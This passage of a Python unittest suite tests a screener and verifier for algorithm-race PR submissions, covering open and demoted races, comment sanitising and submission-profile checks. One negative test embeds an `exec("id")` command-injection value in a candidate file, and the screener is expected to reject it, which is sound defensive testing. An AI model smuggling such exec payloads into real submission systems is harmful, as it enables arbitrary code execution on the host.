                            self.assertIn(expected_item, assumptions)
            finally:
                os.environ["PATH"] = old_path

    def test_cert_free_o02_alg_allowed_and_incorrect_rejected(self) -> None:
        import tempfile
        import run_pr_verification as rpv

        eng_root = REPO_ROOT.parent / "race-to-zero-engine"
        if not eng_root.is_dir():
            self.skipTest("Sibling race-to-zero-engine checkout unavailable.")
        if str(eng_root) not in sys.path:
            sys.path.insert(0, str(eng_root))
        from checkers.bean import sbean as eng_sbean

        valid_nocert = (eng_sbean.SAMPLE_SBEAN_O02_V1.split("  cert topk_cert")[0] + "}\n").encode("utf-8")
        invalid_nocert = (
            b"#@sbean version=2\n#@kind alg\n#@race O02\n#@spec_version 1\n"
            b"#@case O02-1\n#@parent baseline\nalg o02_tiny_bad {\n"
            b"  network topk_net(width: 16, top_k: 3) {\n    cmp(0, 1);\n  }\n}\n"
        )

        with tempfile.TemporaryDirectory(prefix="rtz_nocert_") as td:
            td_path = Path(td)
            fake_root = td_path / "ver_root"
            (fake_root / "snapshots" / "public").mkdir(parents=True)
            (fake_root / "snapshots" / "public" / "snapshot.json").write_text(
                json.dumps({
                    "intake_paused": False,
                    "open_races": [{
                        "id": "O02",
                        "spec_version": 1,
                        "status": "open",
                        "cases": [{"case_id": "O02-1", "search_space_status": "open"}],
                    }],
                    "entries": [],
                }),
                encoding="utf-8",
            )
            for sub in ("checkers", "challenges", "transparency", "security"):
                (fake_root / sub).symlink_to(eng_root / sub)

            for idx, (raw, exp_accepted, exp_rej) in enumerate(
                ((valid_nocert, True, None), (invalid_nocert, False, "mathematically_incorrect")),
                start=21,
            ):
                sub_id = f"sub-o02-nocert-{idx}"
                meta = _make_metadata(
                    race_id="O02",
                    spec_version=1,
                    submission_id=sub_id,
                    case_id="O02-1",
                    candidate_file="candidate.sbean",
                    candidate_bytes=raw,
                )
                meta_b = _json_bytes(meta)
                prefix = f"submissions/O02/v1/{sub_id}"
                sres = screener.screen_pr_files([
                    screener.PRFileEntry(f"{prefix}/candidate.sbean", content_bytes=raw),
                    screener.PRFileEntry(f"{prefix}/metadata.json", content_bytes=meta_b),
                ])
                self.assertTrue(sres.ok, sres.errors)

                d = td_path / f"c_{idx}"
                d.mkdir()
                (d / "candidate.sbean").write_bytes(raw)
                (d / "metadata.json").write_bytes(meta_b)
                vres = rpv.run_verify(
                    verifier_root=fake_root,
                    screen_report=sres.to_dict(),
                    candidate_dir=d,
                    pr_number=idx,
                    pr_head_sha="a" * 40,
                    verifier_commit_sha="d" * 40,
                    replay_lean=False,
                )
                self.assertEqual(vres["accepted"], exp_accepted, vres)
                self.assertEqual(vres["rejection_category"], exp_rej, vres)
                self.assertEqual(vres["search_space_status"], "open")
                self.assertEqual(vres["source_kind"], "sbean")
                if exp_accepted:
                    self.assertEqual(vres["cost"], 35)
                else:
                    self.assertIn("counterexample", str(vres["reason"]).lower())

    def test_wave_c_66_open_races_all_six_families_and_non_closing_comments(self) -> None:
        import tempfile
        import run_pr_verification as rpv

        # Closing keywords MUST be neutralized in PR comments (Research thread: #N only).
        for raw_txt in (
            "Fixes #42 and closes #7",
            "Resolves: #99",
            "Closed https://github.com/race-to-zero/open-algorithm-agents/issues/12",
            "Fixes race-to-zero/open-algorithm-agents#42",
            "Resolves: gh-15",
            "Close GH-9",
        ):
            cleaned = rpv.sanitize_comment_text(raw_txt)
            self.assertIsNone(rpv._CLOSING_KEYWORD_RE.search(cleaned), cleaned)

        eng_root = REPO_ROOT.parent / "race-to-zero-engine"
        open_reg_path = eng_root / "challenges" / "open_races.json"
        if not open_reg_path.is_file():
            self.skipTest("Sibling race-to-zero-engine open_races.json unavailable.")

        open_doc = json.loads(open_reg_path.read_text(encoding="utf-8"))
        open_entries = [r for r in open_doc["races"] if r.get("activation_status") == "open"]
        specs = rpv.load_open_race_specs(eng_root)
        self.assertEqual(len(specs), len(open_entries))
        self.assertEqual(
            set(specs.keys()),
            {(r["race_id"], int(r["spec_version"])) for r in open_entries},
        )

        snapshot_open = [
            {
                "id": r["race_id"],
                "spec_version": r["spec_version"],
                "status": "open",
                "cases": [
                    {"case_id": c["case_id"], "search_space_status": c.get("search_space_status", "open")}
                    for c in r["cases"]
                ],
            }
            for r in open_entries
        ]

        # Test one representative race for EVERY checker_family currently open in open_races.json.
        seen_families: set[str] = set()
        representatives: list[tuple[str, int, str, str]] = []
        for r in open_entries:
            fam = str(r.get("checker_family") or "")
            if r["race_id"] in ("N03", "O02") or fam in seen_families:
                continue
            seen_families.add(fam)
            representatives.append((r["race_id"], int(r["spec_version"]), r["cases"][0]["case_id"], fam))
        self.assertTrue(representatives, "Expected at least one non-N03/O02 open race representative.")

        mapped_first = representatives[0]
        mapped_second = representatives[1] if len(representatives) > 1 else None

        with tempfile.TemporaryDirectory(prefix="rtz_wave_c_") as td:
            td_path = Path(td)
            fake_root = td_path / "ver_root"
            (fake_root / "snapshots" / "public").mkdir(parents=True)
            (fake_root / "snapshots" / "public" / "snapshot.json").write_text(
                json.dumps({"intake_paused": False, "open_races": snapshot_open, "entries": []}),
                encoding="utf-8",
            )
            issues_seed = [
                {
                    "race_id": mapped_first[0],
                    "spec_version": mapped_first[1],
                    "case_id": mapped_first[2],
                    "issue_number": 77,
                }
            ]
            if mapped_second is not None:
                issues_seed.append({
                    "race_id": mapped_second[0],
                    "spec_version": mapped_second[1],
                    "case_id": None,
                    "issue_number": 12,
                })
            (fake_root / "community").mkdir()
            (fake_root / "community" / "research_issues.json").write_text(
                json.dumps({
                    "schema_version": "rtz-research-issues-v1",
                    "repository": "race-to-zero/open-algorithm-agents",
                    "repository_id": 1515721584,
                    "issues": issues_seed,
                }),
                encoding="utf-8",
            )
            for sub in ("checkers", "challenges", "transparency", "security"):
                (fake_root / sub).symlink_to(eng_root / sub)

            for idx, (rid, ver, case_id, expected_family) in enumerate(representatives, start=40):
                self.assertEqual(specs[(rid, ver)]["checker_family"], expected_family)
                ref_sbean = (eng_root / "challenges" / rid / f"v{ver}" / "examples" / f"reference_{case_id}.sbean").read_bytes()
                sub_id = f"sub-{rid.lower()}-v{ver}-001"
                meta = _make_metadata(
                    race_id=rid,
                    spec_version=ver,
                    submission_id=sub_id,
                    case_id=case_id,
                    candidate_file="candidate.sbean",
                    candidate_bytes=ref_sbean,
                )
                meta_b = _json_bytes(meta)
                prefix = f"submissions/{rid}/v{ver}/{sub_id}"
                sres = screener.screen_pr_files([
                    screener.PRFileEntry(f"{prefix}/candidate.sbean", content_bytes=ref_sbean),
                    screener.PRFileEntry(f"{prefix}/metadata.json", content_bytes=meta_b),
                ])
                self.assertTrue(sres.ok, f"{rid}: {sres.errors}")
                self.assertEqual(sres.race_id, rid)

                d = td_path / f"c_{rid}"
                d.mkdir()
                (d / "candidate.sbean").write_bytes(ref_sbean)
                (d / "metadata.json").write_bytes(meta_b)
                vres = rpv.run_verify(
                    verifier_root=fake_root,
                    screen_report=sres.to_dict(),
                    candidate_dir=d,
                    pr_number=idx,
                    pr_head_sha="a" * 40,
                    verifier_commit_sha="e" * 40,
                    replay_lean=False,
                )
                self.assertTrue(vres["accepted"], f"{rid}: {vres}")
                self.assertEqual(vres["case_id"], case_id)
                self.assertEqual(vres["source_kind"], "sbean")
                self.assertEqual(vres["verifier_repo_id"], 1515109377)
                self.assertEqual(vres["incumbent_source"], "verified_reference")
                self.assertFalse(vres["strict_improvement"])
                self.assertTrue(vres["matches_reference_plan"], f"{rid}: expected matches_reference_plan=True")
                if rid == mapped_first[0]:
                    self.assertEqual(vres["research_issue_number"], 77)
                elif mapped_second is not None and rid == mapped_second[0]:
                    self.assertEqual(vres["research_issue_number"], 12)
                else:
                    self.assertIsNone(vres["research_issue_number"])

            # Publish gate comment includes Research thread: #N and strips closing keywords.
            gate_src = (REPO_ROOT / "scripts" / "pr_publish_gate.py").read_text(encoding="utf-8")
            self.assertIn("Research thread: #{issue_num}", gate_src)
            self.assertIn("_CLOSING_KEYWORD_RE", gate_src)

    def test_dynamic_open_races_cl13_and_demoted_race_rejection(self) -> None:
        import tempfile
        import run_pr_verification as rpv

        # 1. Screener accepts CL* classical format and rejects malformed race IDs.
        cl13_sbean = (
            b"#@sbean version=2\n#@kind alg\n#@race CL13\n#@spec_version 1\n"
            b"#@case CL13-1\n#@parent baseline\nalg cl13_net {\n"
            b"  network sort_net(width: 4, top_k: 4) { cmp(0, 1); cmp(2, 3); }\n}\n"
        )
        m_cl13 = _make_metadata(
            race_id="CL13",
            spec_version=1,
            submission_id="sub-cl13-001",
            case_id="CL13-1",
            candidate_bytes=cl13_sbean,
        )
        res_cl13 = screener.screen_pr_files([
            screener.PRFileEntry("submissions/CL13/v1/sub-cl13-001/candidate.sbean", content_bytes=cl13_sbean),
            screener.PRFileEntry("submissions/CL13/v1/sub-cl13-001/metadata.json", content_bytes=_json_bytes(m_cl13)),
        ])
        self.assertTrue(res_cl13.ok, res_cl13.errors)
        self.assertEqual(res_cl13.race_id, "CL13")

        # AD01 / SP01 P1 GraphElimination race IDs accepted.
        for ge_rid, ge_case, ge_mode in (("AD01", "AD01-1", "jacobian"), ("SP01", "SP01-1", "fill_in")):
            ge_sbean = (
                f"#@sbean version=2\n#@kind alg\n#@race {ge_rid}\n#@spec_version 1\n"
                f"#@case {ge_case}\n#@parent baseline\nalg ge_test {{\n"
                f"  graph_elim main(mode: {ge_mode}) {{ order [0, 1, 2]; }}\n}}\n"
            ).encode("utf-8")
            m_ge = _make_metadata(
                race_id=ge_rid, spec_version=1, submission_id=f"sub-{ge_rid.lower()}-001",
                case_id=ge_case, candidate_bytes=ge_sbean,
            )
            res_ge = screener.screen_pr_files([
                screener.PRFileEntry(f"submissions/{ge_rid}/v1/sub-{ge_rid.lower()}-001/candidate.sbean", content_bytes=ge_sbean),
                screener.PRFileEntry(f"submissions/{ge_rid}/v1/sub-{ge_rid.lower()}-001/metadata.json", content_bytes=_json_bytes(m_ge)),
            ])
            self.assertTrue(res_ge.ok, res_ge.errors)

        # Declarative comm_comp_schedule exec(...) accepted; arbitrary exec still rejected.
        cc_ok = (
            b"#@sbean version=2\n#@kind alg\n#@race ML084\n#@spec_version 1\n"
            b"#@case ML084-1\n#@parent baseline\nalg cc_ok {\n"
            b"  comm_comp_schedule main(ranks: 3, chunks: 6, tasks: 6) {\n"
            b"    send(0 -> 1, chunk: 0, start: 0, dur: 3);\n"
            b"    exec(rank: 0, task: 0, start: 0, dur: 4);\n"
            b"  }\n}\n"
        )
        m_cc = _make_metadata(
            race_id="ML084", spec_version=1, submission_id="sub-ml084-001",
            case_id="ML084-1", candidate_bytes=cc_ok,
        )
        res_cc = screener.screen_pr_files([
            screener.PRFileEntry("submissions/ML084/v1/sub-ml084-001/candidate.sbean", content_bytes=cc_ok),
            screener.PRFileEntry("submissions/ML084/v1/sub-ml084-001/metadata.json", content_bytes=_json_bytes(m_cc)),
        ])
        self.assertTrue(res_cc.ok, res_cc.errors)

        for label, bad_cc in (
            ("non_comm_comp_exec", b"#@sbean version=2\n#@kind alg\n#@race ML084\n#@spec_version 1\n#@case ML084-1\n#@parent baseline\nalg bad {\n  exec(rank: 0, task: 0, start: 0, dur: 4);\n}\n"),
            ("python_exec_in_comm_comp", b"#@sbean version=2\n#@kind alg\n#@race ML084\n#@spec_version 1\n#@case ML084-1\n#@parent baseline\nalg bad {\n  comm_comp_schedule main(ranks: 3, chunks: 6, tasks: 6) {\n    exec(\"id\");\n  }\n}\n"),
        ):
            m_bcc = _make_metadata(
                race_id="ML084", spec_version=1, submission_id="sub-ml084-bad",
                case_id="ML084-1", candidate_bytes=bad_cc,
            )
            res_bcc = screener.screen_pr_files([
                screener.PRFileEntry("submissions/ML084/v1/sub-ml084-bad/candidate.sbean", content_bytes=bad_cc),
                screener.PRFileEntry("submissions/ML084/v1/sub-ml084-bad/metadata.json", content_bytes=_json_bytes(m_bcc)),
            ])
            self.assertFalse(res_bcc.ok, f"Expected rejection for {label}")

        for bad_rid in ("CL999", "cl13", "AB1", "OPT-01"):
            m_bad = _make_metadata(
                race_id=bad_rid,
                spec_version=1,
                submission_id="sub-bad-rid",
                candidate_bytes=cl13_sbean,
            )
            res_bad = screener.screen_pr_files([
                screener.PRFileEntry(f"submissions/{bad_rid}/v1/sub-bad-rid/candidate.sbean", content_bytes=cl13_sbean),
                screener.PRFileEntry(f"submissions/{bad_rid}/v1/sub-bad-rid/metadata.json", content_bytes=_json_bytes(m_bad)),
            ])
            self.assertFalse(res_bad.ok, f"Expected rejection for invalid race_id {bad_rid}")

        # 2. load_open_race_specs loads CL13 (open) and excludes demoted draft races (CL01, A05, M03).
        with tempfile.TemporaryDirectory(prefix="rtz_demoted_") as td:
            td_path = Path(td)
            fake_root = td_path / "ver_root"
            (fake_root / "challenges").mkdir(parents=True)
            (fake_root / "snapshots" / "public").mkdir(parents=True)
            (fake_root / "challenges" / "open_races.json").write_text(
                json.dumps({
                    "schema_version": "rtz-open-races-v1",
                    "races": [
                        {
                            "race_id": "CL13",
                            "slug": "cl13-v1",
                            "spec_version": 1,
                            "package_path": "challenges/CL13/v1",
                            "activation_status": "open",
                            "checker_family": "ComparatorNetwork",
                            "lean_theorem": "RaceToZero.Families.ComparatorNetwork.checkStableSortNet_sound",
                            "alg_block": "network",
                            "alg_submode": "stable_sort",
                            "cases": [{"case_id": "CL13-1", "baseline_cost": 10, "reference_cost": 6}],
                        },
                        {
                            "race_id": "CL01",
                            "slug": "cl01-v1",
                            "spec_version": 1,
                            "package_path": "challenges/CL01/v1",
                            "activation_status": "draft",
                            "cases": [{"case_id": "CL01-1"}],
                        },
                        {
                            "race_id": "A05",
                            "slug": "a05-v1",
                            "spec_version": 1,
                            "package_path": "challenges/A05/v1",
                            "activation_status": "draft",
                            "cases": [{"case_id": "A05-1"}],
                        },
                        {
                            "race_id": "M03",
                            "slug": "m03-v1",
                            "spec_version": 1,
                            "package_path": "challenges/M03/v1",
                            "activation_status": "draft",
                            "cases": [{"case_id": "M03-1"}],
                        },
                    ],
                }),
                encoding="utf-8",
            )
            loaded = rpv.load_open_race_specs(fake_root)
            self.assertIn(("CL13", 1), loaded)
            self.assertEqual(loaded[("CL13", 1)]["alg_submode"], "stable_sort")
            for closed_key in (("CL01", 1), ("A05", 1), ("M03", 1)):
                self.assertNotIn(closed_key, loaded)

            # Even if snapshot.json erroneously lists a demoted race, run_verify fails closed.
            (fake_root / "snapshots" / "public" / "snapshot.json").write_text(
                json.dumps({
                    "intake_paused": False,
                    "open_races": [
                        {"id": "CL13", "spec_version": 1, "status": "open"},
                        {"id": "CL01", "spec_version": 1, "status": "open"},
                        {"id": "A05", "spec_version": 1, "status": "open"},
                    ],
                    "entries": [],
                }),
                encoding="utf-8",
            )
            for idx, (demoted_rid, case_id) in enumerate((("CL01", "CL01-1"), ("A05", "A05-1"), ("M03", "M03-1")), start=90):
                d = td_path / f"dem_{demoted_rid}"
                d.mkdir()
                raw = f"#@sbean version=2\n#@kind alg\n#@race {demoted_rid}\n#@spec_version 1\n#@case {case_id}\n#@parent baseline\nalg a {{}}\n".encode("utf-8")
                (d / "candidate.sbean").write_bytes(raw)
                (d / "metadata.json").write_bytes(_json_bytes(_make_metadata(
                    race_id=demoted_rid,
                    spec_version=1,
                    submission_id=f"sub-{demoted_rid.lower()}-001",
                    case_id=case_id,
                    candidate_bytes=raw,
                )))
                res_dem = rpv.run_verify(
                    verifier_root=fake_root,
                    screen_report={
                        "ok": True,
                        "race_id": demoted_rid,
                        "spec_version": 1,
                        "case_id": case_id,
                        "submission_id": f"sub-{demoted_rid.lower()}-001",
                        "submission_dir": f"submissions/{demoted_rid}/v1/sub-{demoted_rid.lower()}-001",
                        "candidate_file": "candidate.sbean",
                        "candidate_sha256": _sha256(raw),
                    },
                    candidate_dir=d,
                    pr_number=idx,
                    pr_head_sha="a" * 40,
                    verifier_commit_sha="f" * 40,
                    replay_lean=False,
                )
                self.assertFalse(res_dem["accepted"], f"{demoted_rid} must be rejected")
                self.assertFalse(res_dem["strict_improvement"])
                self.assertIn("race_not_open_for_competitive_verification", str(res_dem["reason"]))

            # Also verify no workflow in flagship repo hardcodes any race IDs.
            for wf in (REPO_ROOT / ".github" / "workflows").glob("*.yml"):
                active = "\n".join(ln for ln in wf.read_text(encoding="utf-8").splitlines() if not ln.lstrip().startswith("#"))
                self.assertNotIn("CL01", active, wf.name)
                self.assertNotIn("A05", active, wf.name)
                self.assertNotIn("M03", active, wf.name)

    def test_rsi_alpha_opt_profile_separation_and_screening(self) -> None:
        valid_opt = (
            "#@sbean version=2\n"
            "#@kind opt\n"
            "#@race OPT-01\n"
            "#@spec_version 1\n"
            "#@parent none\n"
            "opt alpha_demo_v1 {\n"
            "  capabilities eval_objective;\n"
            "  population_size 1;\n"
            "}\n"
        ).encode("utf-8")
        opt_meta = _make_metadata(
            race_id="OPT-01",
            spec_version=1,
            submission_id="sub-opt-001",
            candidate_bytes=valid_opt,
            track="optimiser",
            candidate_file="candidate.sbean",
        )
        res_ok = screener.screen_pr_files([
            screener.PRFileEntry("submissions/OPT-01/v1/sub-opt-001/candidate.sbean", content_bytes=valid_opt),
            screener.PRFileEntry("submissions/OPT-01/v1/sub-opt-001/metadata.json", content_bytes=_json_bytes(opt_meta)),
        ])
        self.assertTrue(res_ok.ok, res_ok.errors)
        self.assertEqual(res_ok.track, "optimiser")
        self.assertEqual(res_ok.sbean_kind, "opt")

        # Cross-profile attack 1: #@kind opt under algorithm race O02.
        alg_opt = valid_opt.replace(b"#@race OPT-01", b"#@race O02")
        bad_meta1 = _make_metadata(
            race_id="O02", spec_version=1, submission_id="sub-opt-bad1", candidate_bytes=alg_opt
        )
        self.assertFalse(
            screener.screen_pr_files([
                screener.PRFileEntry("submissions/O02/v1/sub-opt-bad1/candidate.sbean", content_bytes=alg_opt),
                screener.PRFileEntry("submissions/O02/v1/sub-opt-bad1/metadata.json", content_bytes=_json_bytes(bad_meta1)),
            ]).ok
        )

        # Cross-profile attack 2: #@kind alg under OPT-01 with track='optimiser'.
        bad_alg = b"#@sbean version=2\n#@kind alg\n#@race OPT-01\n#@spec_version 1\n#@parent none\nalg x {\n  perm p[2] = [0, 1];\n}\n"
        bad_meta2 = _make_metadata(
            race_id="OPT-01",
            spec_version=1,
            submission_id="sub-opt-bad2",
            candidate_bytes=bad_alg,
            track="optimiser",
            candidate_file="candidate.sbean",
        )
        self.assertFalse(
            screener.screen_pr_files([
                screener.PRFileEntry("submissions/OPT-01/v1/sub-opt-bad2/candidate.sbean", content_bytes=bad_alg),
                screener.PRFileEntry("submissions/OPT-01/v1/sub-opt-bad2/metadata.json", content_bytes=_json_bytes(bad_meta2)),
            ]).ok
        )


if __name__ == "__main__":
    unittest.main()
